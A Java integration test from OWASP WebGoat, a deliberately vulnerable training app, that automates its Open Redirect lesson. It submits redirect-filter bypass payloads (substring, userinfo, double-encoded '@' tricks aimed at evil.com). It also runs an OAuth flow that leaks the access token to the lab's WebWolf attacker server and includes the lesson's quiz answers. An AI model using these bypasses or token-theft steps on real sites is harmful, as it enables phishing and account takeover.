/*
 * SPDX-FileCopyrightText: Copyright © 2025 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.integration;

import static io.restassured.RestAssured.given;
import static org.hamcrest.CoreMatchers.containsString;
import static org.hamcrest.CoreMatchers.is;
import static org.hamcrest.MatcherAssert.assertThat;

import io.restassured.path.json.JsonPath;
import java.net.URI;
import java.util.HashMap;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import org.junit.jupiter.api.Test;

public class OpenRedirectIntegrationTest extends IntegrationTest {

  @Test
  public void runTests() {
    startLesson("OpenRedirect");

    Map<String, Object> params = new HashMap<>();

    // Task 1: basic external URL
    params.put("url", "https://evil.test");
    checkAssignment(webGoatUrlConfig.url("OpenRedirect/task1"), params, true);

    // Task 2: naive substring filter bypass
    params.clear();
    params.put("url", "https://webgoat.org.evil.com");
    checkAssignment(webGoatUrlConfig.url("OpenRedirect/task2"), params, true);

    // Task 3: userinfo based host confusion
    params.clear();
    params.put("target", "https://webgoat.local@evil.com");
    params.put("token", "abc123");
    checkAssignment(webGoatUrlConfig.url("OpenRedirect/task3"), params, true);

    // Task 4: double-encoding bypass
    params.clear();
    params.put("target", "https://webgoat.local%2540evil.com");
    JsonPath task4Response =
        given()
            .when()
            .relaxedHTTPSValidation()
            .cookie("JSESSIONID", getWebGoatCookie())
            .formParams(params)
            .post(webGoatUrlConfig.url("OpenRedirect/task4"))
            .then()
            .statusCode(200)
            .extract()
            .jsonPath();

    assertThat(task4Response.getBoolean("lessonCompleted"), is(true));
    assertThat(
        task4Response.getString("output"), containsString("Double decode reveals external host"));
    assertThat(task4Response.getString("output"), containsString("2nd host: evil.com"));

    // Task 5: the unchecked OAuth callback delivers the access token to WebWolf
    String token = stealToken("OpenRedirect/oauth/authenticate/goatprovider", webWolfUrlConfig.url("landing/task5"));
    given()
        .when()
        .cookie("JSESSIONID", getWebGoatCookie())
        .header("Authorization", "Bearer " + token)
        .get(webGoatUrlConfig.url("OpenRedirect/oauth/api/me"))
        .then()
        .statusCode(200)
        .body("user", is(getUser()));
    params.clear();
    params.put("token", token);
    checkAssignment(webGoatUrlConfig.url("OpenRedirect/task5"), params, true);

    // Task 5b: userinfo bypasses the prefix check on the callback
    String userinfoCallback =
        webGoatUrlConfig.getBaseUrl() + "@" + webWolfUrlConfig.host() + ":" + webWolfUrlConfig.port()
            + "/" + webWolfUrlConfig.contextPath() + "/landing/task5b";
    params.clear();
    params.put("token", stealToken("OpenRedirect/oauth/v2/authenticate/goatprovider", userinfoCallback));
    checkAssignment(webGoatUrlConfig.url("OpenRedirect/task5b"), params, true);

    // Quiz completion with correct solutions
    JsonPath quizResponse =
        given()
            .when()
            .relaxedHTTPSValidation()
            .cookie("JSESSIONID", getWebGoatCookie())
            .formParam("question_0_solution", "0")
            .formParam("question_1_solution", "2")
            .formParam("question_2_solution", "0")
            .formParam("question_3_solution", "0")
            .formParam("question_4_solution", "1")
            .post(webGoatUrlConfig.url("OpenRedirect/quiz"))
            .then()
            .statusCode(200)
            .extract()
            .jsonPath();

    assertThat(quizResponse.getBoolean("lessonCompleted"), is(true));

    // Mitigation check requires external absolute URL
    params.clear();
    params.put("url", "https://attacker.integration");
    JsonPath mitigationResponse =
        given()
            .when()
            .relaxedHTTPSValidation()
            .cookie("JSESSIONID", getWebGoatCookie())
            .formParams(params)
            .post(webGoatUrlConfig.url("OpenRedirect/mitigation"))
            .then()
            .statusCode(200)
            .extract()
            .jsonPath();

    assertThat(mitigationResponse.getBoolean("lessonCompleted"), is(true));
    assertThat(mitigationResponse.getString("output"), containsString("safe internal path"));

    checkResults("OpenRedirect");
  }

  /**
   * Runs GoatShop's login with the given callback, lets the browser part (here: REST Assured) follow
   * the redirect to WebWolf, and reads the token back from WebWolf's request log.
   */
  private String stealToken(String authenticatePath, String callback) {
    given()
        .when()
        .redirects()
        .follow(false)
        .cookie("JSESSIONID", getWebGoatCookie())
        .queryParam("callback", callback)
        .get(webGoatUrlConfig.url(authenticatePath))
        .then()
        .statusCode(302);
    String callbackUrl =
        given()
            .when()
            .redirects()
            .follow(false)
            .cookie("JSESSIONID", getWebGoatCookie())
            .post(webGoatUrlConfig.url("OpenRedirect/oauth/provider/approve"))
            .then()
            .statusCode(302)
            .extract()
            .header("Location");
    String location =
        given()
            .when()
            .redirects()
            .follow(false)
            .cookie("JSESSIONID", getWebGoatCookie())
            .urlEncodingEnabled(false)
            .get(URI.create(webGoatUrlConfig.getBaseUrl()).resolve(callbackUrl).toString())
            .then()
            .statusCode(302)
            .extract()
            .header("Location");
    assertThat(location, containsString("access_token="));

    // The victim's browser arrives at WebWolf (userinfo is not part of the request)
    URI target = URI.create(location);
    given()
        .when()
        .urlEncodingEnabled(false)
        .get("http://" + target.getHost() + ":" + target.getPort() + target.getRawPath() + "?" + target.getRawQuery())
        .then()
        .statusCode(200);

    String requests =
        given()
            .when()
            .cookie("WEBWOLFSESSION", getWebWolfCookie())
            .get(webWolfUrlConfig.url("requests"))
            .then()
            .extract()
            .asString();
    Matcher matcher = Pattern.compile("access_token=([A-Za-z0-9_-]{22})").matcher(location);
    assertThat(matcher.find(), is(true));
    String token = matcher.group(1);
    assertThat("WebWolf logged the token", requests, containsString("access_token=" + token));
    return token;
  }
}
